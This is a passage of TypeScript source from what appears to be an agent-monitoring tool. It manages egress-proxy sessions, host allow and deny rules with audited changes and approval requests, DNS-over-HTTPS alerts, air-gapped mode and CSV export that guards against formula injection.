    return { days, scanned: Math.min(scanned, 100_000), matched, would_decision: p.spec.decision, samples: samples.reverse(), by_day: [...byDay].sort(), agents: [...agents].sort((a, b) => b[1] - a[1]) };
  }

  // ---------- egress (item 15) ----------
  openProxySession(agentType: string, opts: { intercept?: boolean; root_pid?: number | null } = {}) {
    if (!/^[a-zA-Z0-9._-]{1,64}$/.test(agentType)) throw new HttpError(422, 'invalid agent type');
    const sessionId = `run:${agentType}:${randomUUID().slice(0, 8)}`;
    const s = this.proxy.openSession(sessionId, agentType, !!opts.intercept, opts.root_pid ?? null);
    this.hub.openSession(s);
    // The learning period (egress.learn_days) starts with the first proxied session.
    if (this.cfg().egress.mode === 'learn' && this.cfg().egress.learn_started_at == null) this.config.update({ egress: { learn_started_at: Date.now() } });
    this.enqueue({ event_type: 'session_started', source: 'api', agent_type: agentType, adapter_id: agentType, session_id: sessionId, payload: { via: 'cortextrace run' } });
    return { session_id: sessionId, token: s.token, proxy: `http://127.0.0.1:${this.cfg().egress.port}` };
  }

  closeProxySession(sessionId: string, token: string) {
    const own = this.proxy.activeSessions().find((x) => x.session_id === sessionId);
    if (!own) return { ok: true };
    // only the holder of the session credential may close it
    if (!this.proxySessionToken(sessionId, token)) throw new HttpError(403, 'not your session');
    this.proxy.closeSession(sessionId);
    void this.hub.closeSession(sessionId, 'session_end').catch(() => {});
    this.gate.sessionEnded(sessionId);
    this.enqueue({ event_type: 'session_completed', source: 'api', agent_type: own.agent_type, adapter_id: own.agent_type, session_id: sessionId, payload: { via: 'cortextrace run' } });
    return { ok: true };
  }

  private proxySessionToken(sessionId: string, token: string) {
    return (this.proxy as unknown as { sessions: Map<string, ProxySession> }).sessions.get(token)?.session_id === sessionId;
  }

  private async egressDecide(sess: ProxySession, host: string, port: number, url: string | null) {
    const cfg = this.cfg();
    if (!cfg.features.egress) return { allowed: true, reason: 'egress control disabled' };
    if (this.gate.isKilled(sess.session_id)) return { allowed: false, reason: 'this session was killed' };
    // item 46: in air-gapped mode nothing leaves for the internet, even if an egress rule would allow it
    if (cfg.mode.air_gapped && !internalHostAllowed(host, cfg.mode.internal_hosts)) return { allowed: false, reason: 'air-gapped mode: only loopback and mode.internal_hosts are reachable' };
    const v = this.egress.check(sess.agent_type, host, port, cfg.egress.mode, cfg.egress.block_doh);
    if (v.doh && !this.dohFlagged.has(`${sess.agent_type}|${host}`)) {
      this.dohFlagged.add(`${sess.agent_type}|${host}`);
      this.raiseSystemAlert('egress.doh', 'Agent used a DNS-over-HTTPS resolver', `${sess.agent_type} connected to ${host}, a DNS-over-HTTPS resolver that hides lookups from network monitoring.`, 'MEDIUM', sess.session_id, sess.agent_type);
    }
    if (!v.allowed) return { allowed: false, reason: v.reason };
    // Gate policies on network actions also apply (deny wins). Proxied connections are never held: an ask is a block
    // with "Request access".
    const r = await this.gate.decide({ kind: 'network', target: `${host}:${port}`, arguments: url ? { url } : {}, agent_type: sess.agent_type, session_id: sess.session_id, device_id: this.deviceId }, { hold: false });
    if (r.decision !== 'allow') return { allowed: false, reason: r.reason };
    const eventId = randomUUID();
    this.hub.noteEgressEvent(sess.session_id, host, eventId);
    this.enqueue({ event_id: eventId, event_type: 'network_connection_metadata', source: 'network', agent_type: sess.agent_type, adapter_id: sess.agent_type, session_id: sess.session_id, payload: { host, remote_port: port, url: url ?? undefined, direction: 'outbound', via: 'egress_proxy', egress_mode: v.mode } });
    return { allowed: true, reason: v.reason };
  }

  private egressBlocked(sess: ProxySession, host: string, port: number, reason: string) {
    const b = { id: randomUUID(), ts: Date.now(), session_id: sess.session_id, agent_type: sess.agent_type, host, port, reason, requested: null as string | null };
    this.blocked.unshift(b);
    if (this.blocked.length > 200) this.blocked.pop();
    this.enqueue({ event_type: 'egress_blocked', source: 'network', agent_type: sess.agent_type, adapter_id: sess.agent_type, session_id: sess.session_id, severity: 'MEDIUM', decision: 'deny', payload: { host, remote_port: port, reason, blocked_id: b.id } });
  }

  blockedConnections() { return this.blocked; }

  /** Developer's "Request access" on a blocked destination: opens an approval; approving adds an allow rule. */
  requestEgressAccess(blockedId: string) {
    const b = this.blocked.find((x) => x.id === blockedId);
    if (!b) throw new HttpError(404, 'blocked connection not found');
    if (b.requested) return this.gate.approvals.get(b.requested);
    const a = this.gate.requestAccess({ kind: 'network', target: `${b.host}:${b.port}`, arguments: { host: b.host, port: b.port }, agent_type: b.agent_type, session_id: b.session_id, workspace: null, tool_name: null, classification: null, user_id: null, device_id: this.deviceId }, `${b.agent_type} was blocked from ${b.host}:${b.port}: ${b.reason}`);
    b.requested = a.approval_id;
    return a;
  }

  private grantAccess(a: Approval, ctx: ChangeContext) {
    const host = String(a.request.arguments.host ?? ''), port = Number(a.request.arguments.port ?? 0);
    if (!host || !port) return;
    this.addEgressRule({ scope: a.agent_type, host_pattern: host, cidr: null, port, action: 'allow', expires_at: null, source: 'approval' }, { ...ctx, reason: ctx.reason ?? `access request ${a.approval_id} approved` });
  }

  addEgressRule(r: { scope: string; host_pattern: string | null; cidr: string | null; port: number | null; action: 'allow' | 'deny'; expires_at: number | null; source: 'template' | 'learned' | 'approval' | 'manual' }, ctx: ChangeContext) {
    if (r.action === 'allow') checkChange(ctx, [`allow ${r.scope} to reach ${r.host_pattern ?? r.cidr}${r.port ? `:${r.port}` : ''}`]);
    this.audit.append({ actor: ctx.actor, action: 'egress.rule_added', category: r.action === 'allow' ? 'protection' : 'policy', target: `${r.scope} ${r.action} ${r.host_pattern ?? r.cidr}:${r.port ?? '*'}`, subject: r.scope, after: r, reason: ctx.reason ?? null });
    return this.egress.addRule({ ...r, created_by: ctx.actor.id });
  }

  removeEgressRule(ruleId: string, ctx: ChangeContext) {
    const r = this.egress.rules().find((x) => x.rule_id === ruleId);
    if (!r) throw new HttpError(404, 'rule not found');
    if (r.action === 'deny') checkChange(ctx, [`remove a deny rule for ${r.host_pattern ?? r.cidr}`]);
    this.audit.append({ actor: ctx.actor, action: 'egress.rule_removed', category: r.action === 'deny' ? 'protection' : 'policy', target: ruleId, subject: r.scope, before: r, reason: ctx.reason ?? null });
    this.egress.removeRule(ruleId);
  }

  /** Learning view: destinations seen per agent, plus the template, as the proposed allowlist. */
  egressProposal(agentType: string) {
    const learned = this.egress.proposal(agentType);
    const template = [...(EGRESS_TEMPLATES[agentType] ?? []), ...EGRESS_TEMPLATES['*']!].map((t) => { const [host, port] = t.split(':'); return { host: host!, port: Number(port) }; });
    return { learned, template };
  }

  /** "Switch to Enforce": the accepted destinations become allow rules, then enforcement starts (audited). */
  enforceEgress(accept: { scope: string; host: string; port: number; source: 'learned' | 'template' }[], ctx: ChangeContext) {
    const existing = new Set(this.egress.rules().map((r) => `${r.scope}|${r.host_pattern}|${r.port}`));
    let added = 0;
    for (const a of accept) {
      if (existing.has(`${a.scope}|${a.host}|${a.port}`)) continue;
      this.egress.addRule({ scope: a.scope, host_pattern: a.host, cidr: null, port: a.port, action: 'allow', expires_at: null, source: a.source, created_by: ctx.actor.id });
      added++;
    }
    this.audit.append({ actor: ctx.actor, action: 'egress.enforced', category: 'policy', target: 'egress', after: { rules_added: added, destinations: accept.length }, reason: ctx.reason ?? null });
    this.config.update({ egress: { mode: 'enforce' } }, ctx);
    return { added };
  }

  noteRejected(r: RejectedRequest) {
    this.rejected.push(r);
    if (this.rejected.length > 50) this.rejected.shift();
  }

  securityStatus() {
    return {
      interfaces: this.interfaces, read_enabled: this.cfg().api.read_enabled, token_issued_at: this.tokens.issued_at,
      device_id: this.deviceId, ingest_header_file: this.ingestHeaderFile, rejected: [...this.rejected].reverse(),
      audit: {
        head: this.audit.head(), last_verify: this.lastVerify,
        remote: this.remoteAnchorConfig() ? { url: this.cfg().audit.remote_anchor_url, status: this.remoteStatus } : null,
      },
    };
  }
}

export class HttpError extends Error {
  readonly status: number;
  /** machine-readable code for v2 error bodies; defaults by status */
  readonly code: string | undefined;
  constructor(status: number, message: string, code?: string) { super(message); this.status = status; this.code = code; }
}

const normPath = (p: string) => p.replace(/\\/g, '/').toLowerCase();
const basenameOf = (p: string) => String(p).split(/[\\/]/).filter(Boolean).pop() ?? String(p);
let cachedUser: string | null = null;
const userName = () => (cachedUser ??= (() => { try { return userInfo().username; } catch { return null; } })());

export function pickBucket(spanMs: number) {
  const target = spanMs / 60;
  const steps = [10_000, 30_000, 60_000, 5 * 60_000, 15 * 60_000, 3600_000, 3 * 3600_000, 6 * 3600_000, 86400_000];
  return steps.find((s) => s >= target) ?? 86400_000;
}

function csvCell(v: unknown) {
  const s = v == null ? '' : typeof v === 'string' ? v : JSON.stringify(v);
  // Neutralise spreadsheet formula injection as well as quoting.
  const safe = /^[=+\-@\t\r]/.test(s) ? `'${s}` : s;
  return /[",\n\r]/.test(safe) ? `"${safe.replace(/"/g, '""')}"` : safe;
}
